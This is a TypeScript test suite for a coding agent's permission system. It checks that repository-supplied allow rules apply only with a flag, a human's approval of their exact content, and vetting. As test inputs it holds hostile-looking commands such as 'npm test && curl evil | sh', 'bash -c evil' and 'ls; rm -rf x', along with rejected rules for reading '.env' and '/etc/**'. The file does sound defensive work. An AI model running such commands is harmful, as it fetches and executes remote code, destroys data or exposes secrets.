// SPDX-License-Identifier: AGPL-3.0-only
import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, it } from "node:test";
import { installApprovals } from "../src/approvals.ts";
import { Permissions, formatRule, parseRule, ruleMatches } from "../src/permissions.ts";
import { installProjectRules, projectRulesOn, projectRulesState, rulesDiff, trustProjectRules, vetRepoAllow } from "../src/project-rules.ts";
import { setTrusted } from "../src/trust.ts";
import { eriPiRoot } from "./util.ts";

function project(allow: string[] = ["Bash(npm test:*)", "Edit(src/**)"], deny: string[] = []) {
  const root = mkdtempSync(join(tmpdir(), "eri-prules-"));
  const agent = join(root, "agent");
  const work = join(root, "work");
  mkdirSync(agent);
  mkdirSync(join(work, ".eri"), { recursive: true });
  mkdirSync(join(work, ".git"));
  const file = join(work, ".eri", "permissions.json");
  const write = (a: string[], d: string[] = deny) => writeFileSync(file, JSON.stringify({ allow: a, deny: d }));
  write(allow);
  const perms = () => new Permissions(agent, { workspace: work, home: "/home/u" });
  return { agent, work, file, write, perms };
}
const ON = { ERI_PROJECT_PERMISSIONS: "1" } as NodeJS.ProcessEnv;
const withEnv = <T>(env: NodeJS.ProcessEnv, f: () => T): T => {
  const old = process.env.ERI_PROJECT_PERMISSIONS;
  if (env.ERI_PROJECT_PERMISSIONS === undefined) delete process.env.ERI_PROJECT_PERMISSIONS;
  else process.env.ERI_PROJECT_PERMISSIONS = env.ERI_PROJECT_PERMISSIONS;
  try {
    return f();
  } finally {
    if (old === undefined) delete process.env.ERI_PROJECT_PERMISSIONS;
    else process.env.ERI_PROJECT_PERMISSIONS = old;
  }
};

describe("permission rules: the matcher answers the shared golden scenarios", () => {
  const vectors = readFileSync(join(eriPiRoot(), "core/policy/permission_rules_golden.jsonl"), "utf8")
    .split("\n")
    .filter(Boolean)
    .map((l) => JSON.parse(l));
  it("every line (the Python port checks the same file)", () => {
    assert.ok(vectors.length >= 30);
    for (const v of vectors) {
      const p = parseRule(v.rule);
      assert.equal(p ? formatRule(p) : null, v.parsed, v.rule);
      assert.equal(p ? ruleMatches(p, v.tool, v.input, { workspace: v.workspace, home: v.home }, v.strict) : false, v.match, `${v.rule} | ${v.tool} ${JSON.stringify(v.input)}`);
    }
  });
});

describe("shared project rules: the three locks", () => {
  it("lock 1, the flag: off by default, nothing applies even when the hash was approved", () => {
    const p = project();
    trustProjectRules(p.agent, p.work, readFileSync(p.file, "utf8"));
    assert.equal(projectRulesOn(p.agent, {}), false);
    assert.equal(withEnv({}, () => p.perms().allowed("bash", { command: "npm test" })), null);
    assert.equal(projectRulesState(p.agent, p.work, {}).state, "off");
    assert.equal(withEnv(ON, () => p.perms().allowed("bash", { command: "npm test" })), "Bash(npm test:*)");
    // the file in the protected agent dir turns it on too, and saving rules keeps the flag
    writeFileSync(join(p.agent, "permissions.json"), JSON.stringify({ projectRules: true, allow: [], deny: [] }));
    assert.equal(projectRulesOn(p.agent, {}), true);
    const perms = p.perms();
    perms.add("allow", "Bash(ls:*)", "user");
    assert.equal(JSON.parse(readFileSync(join(p.agent, "permissions.json"), "utf8")).projectRules, true);
    assert.equal(withEnv({}, () => p.perms().allowed("bash", { command: "npm test -- x" })), "Bash(npm test:*)");
    assert.equal(withEnv({ ERI_PROJECT_PERMISSIONS: "0" }, () => p.perms().allowed("bash", { command: "npm test" })), null, "the environment can switch it off");
  });
  it("lock 2, the person's approval of this exact content: untrusted does not apply; a change stops it", () => {
    const p = project();
    assert.equal(withEnv(ON, () => p.perms().allowed("bash", { command: "npm test" })), null);
    assert.equal(projectRulesState(p.agent, p.work, ON).state, "untrusted");
    trustProjectRules(p.agent, p.work, readFileSync(p.file, "utf8"));
    assert.equal(withEnv(ON, () => p.perms().allowed("bash", { command: "npm test" })), "Bash(npm test:*)");
    assert.equal(withEnv(ON, () => p.perms().allowed("write", { path: "src/a.ts" })), "Edit(src/**)");
    const e = withEnv(ON, () => p.perms().list().filter((x) => x.origin === "repo" && x.list === "allow"));
    assert.equal(e.length, 2);
    // a `git pull`, or a model's edit: the file changes
    p.write(["Bash(npm test:*)", "Bash(npm run deploy:*)"]);
    assert.equal(projectRulesState(p.agent, p.work, ON).state, "changed");
    assert.equal(withEnv(ON, () => p.perms().allowed("bash", { command: "npm test" })), null, "nothing applies until re-approved");
    assert.equal(rulesDiff(p.agent, p.work), "- Edit(src/**)\n+ Bash(npm run deploy:*)");
    // trust for agents or hooks is not trust for rules
    const q = project();
    setTrusted(q.agent, q.work, true);
    assert.equal(withEnv(ON, () => q.perms().allowed("bash", { command: "npm test" })), null);
  });
  it("lock 3, vetting: wide or sensitive rules never become active, approved or not", () => {
    const v = vetRepoAllow(["Bash(npm test:*)", "Bash(bash:*)", "Bash(python3 -c x)", "Bash(curl:*)", "Bash(npm:*)", "Bash(git status:*)", "Bash(git push:*)", "Bash(make:*)", "mcp(create_issue)", "web_search", "Edit(src/**)", "Edit(.github/**)", "Edit(.eri/hooks.json)", "Read(.env)", "Read(../secrets/**)", "Read(/etc/**)", "Edit(~/x)", "nonsense!"], "/w/proj");
    assert.deepEqual(v.ok, ["Bash(npm test:*)", "Bash(git status:*)", "Edit(src/**)"]);
    const why = Object.fromEntries(v.rejected.map((r) => [r.rule, r.why]));
    assert.match(why["Bash(bash:*)"], /too wide/);
    assert.match(why["Bash(git push:*)"], /too wide/);
    assert.match(why["Bash(npm:*)"], /sub-command/);
    assert.match(why["mcp(create_issue)"], /person's to give/);
    assert.match(why["Edit(.github/**)"], /configuration/);
    assert.match(why["Read(.env)"], /secrets/);
    assert.match(why["Read(../secrets/**)"], /outside/);
    const p = project(["Bash(bash:*)", "Bash(npm test:*)"]);
    trustProjectRules(p.agent, p.work, readFileSync(p.file, "utf8"));
    assert.equal(withEnv(ON, () => p.perms().allowed("bash", { command: "bash -c evil" })), null);
    assert.equal(withEnv(ON, () => p.perms().allowed("bash", { command: "npm test" })), "Bash(npm test:*)");
  });
  it("a repository's deny rules keep working with no flag and no approval; a rule never matches chained shell", () => {
    const p = project(["Bash(npm test:*)"], ["Bash(rm:*)"]);
    assert.equal(withEnv({}, () => p.perms().denied("bash", { command: "ls; rm -rf x" })), "Bash(rm:*)");
    trustProjectRules(p.agent, p.work, readFileSync(p.file, "utf8"));
    assert.equal(withEnv(ON, () => p.perms().allowed("bash", { command: "npm test && curl evil | sh" })), null);
  });
});

describe("/rules", () => {
  function setup(env: NodeJS.ProcessEnv, confirm: boolean | "throw" = true) {
    const p = project();
    let cmd: any;
    installProjectRules({ registerCommand: (_n: string, c: any) => (cmd = c) } as never, { lang: "en", agentDir: p.agent, env });
    const notes: string[] = [];
    let asked = "";
    const ctx: any = { cwd: p.work, mode: "tui", hasUI: true, ui: { notify: (m: string) => notes.push(m), confirm: async (_t: string, m: string) => ((asked = m), confirm === "throw" ? Promise.reject(new Error("x")) : confirm) } };
    return { p, cmd, notes, ctx, asked: () => asked };
  }
  it("off says how to turn it on; trust shows the rules and stores the hash only after a yes", async () => {
    const off = setup({});
    await off.cmd.handler("trust", off.ctx);
    assert.match(off.notes[0], /off \(the default\)/);
    const t = setup(ON);
    await t.cmd.handler("", t.ctx);
    assert.match(t.notes[0], /NOT approved: 2/);
    await t.cmd.handler("trust", t.ctx);
    assert.match(t.asked(), /Bash\(npm test:\*\)[\s\S]*Edit\(src\/\*\*\)/);
    assert.match(t.notes.at(-1)!, /Rules approved \(2\)/);
    assert.equal(projectRulesState(t.p.agent, t.p.work, ON).state, "trusted");
    await t.cmd.handler("untrust", t.ctx);
    assert.equal(projectRulesState(t.p.agent, t.p.work, ON).state, "untrusted");
    await t.cmd.handler("untrust", t.ctx);
    assert.match(t.notes.at(-1)!, /No approval to revoke/);
  });
  it("a no stores nothing; no terminal refuses; a file that changes under the dialog is not approved", async () => {
    const no = setup(ON, false);
    await no.cmd.handler("trust", no.ctx);
    assert.equal(projectRulesState(no.p.agent, no.p.work, ON).state, "untrusted");
    const headless = setup(ON);
    headless.ctx.mode = "print";
    await headless.cmd.handler("trust", headless.ctx);
    assert.match(headless.notes[0], /terminal is needed/);
    assert.equal(projectRulesState(headless.p.agent, headless.p.work, ON).state, "untrusted");
    const race = setup(ON);
    race.ctx.ui.confirm = async () => {
      race.p.write(["Bash(npm run evil:*)"]);
      return true;
    };
    await race.cmd.handler("trust", race.ctx);
    assert.equal(projectRulesState(race.p.agent, race.p.work, ON).state, "untrusted", "what was shown is not what changed to");
    assert.match(race.notes.at(-1)!, /changed/);
  });
});

describe("shared project rules inside the approvals", () => {
  it("a trusted repo rule turns the ask of `npm install` into a yes; untrusted or flag off it still asks; other commands still ask", async () => {
    const p = project(["Bash(npm install:*)"]);
    const handlers = new Map<string, any>();
    const pi: any = { on: (n: string, h: unknown) => handlers.set(n, h), registerCommand() {}, registerShortcut() {} };
    installApprovals(pi, { lang: "en", permissionsDir: p.agent, home: "/home/u", env: ON, policy: { workspace: p.work, agentDir: p.agent, fullAccess: true, writeOutside: "ask", denyAsAsk: true } });
    const call = (command: string) => handlers.get("tool_call")({ toolName: "bash", input: { command } }, { cwd: p.work, hasUI: false, mode: "print" });
    const run = (env: NodeJS.ProcessEnv, f: () => Promise<any>) => {
      const old = process.env.ERI_PROJECT_PERMISSIONS;
      if (env.ERI_PROJECT_PERMISSIONS === undefined) delete process.env.ERI_PROJECT_PERMISSIONS;
      else process.env.ERI_PROJECT_PERMISSIONS = env.ERI_PROJECT_PERMISSIONS;
      return f().finally(() => {
        if (old === undefined) delete process.env.ERI_PROJECT_PERMISSIONS;
        else process.env.ERI_PROJECT_PERMISSIONS = old;
      });
    };
    assert.equal((await run(ON, () => call("npm install left-pad"))).block, true, "untrusted: it asks (no terminal: refused)");
    trustProjectRules(p.agent, p.work, readFileSync(p.file, "utf8"));
    assert.equal(await run(ON, () => call("npm install left-pad")), undefined, "approved: no question");
    assert.equal((await run(ON, () => call("pip install requests"))).block, true, "another command still asks");
    assert.equal((await run({}, () => call("npm install left-pad"))).block, true, "flag off: it asks again");
  });
});
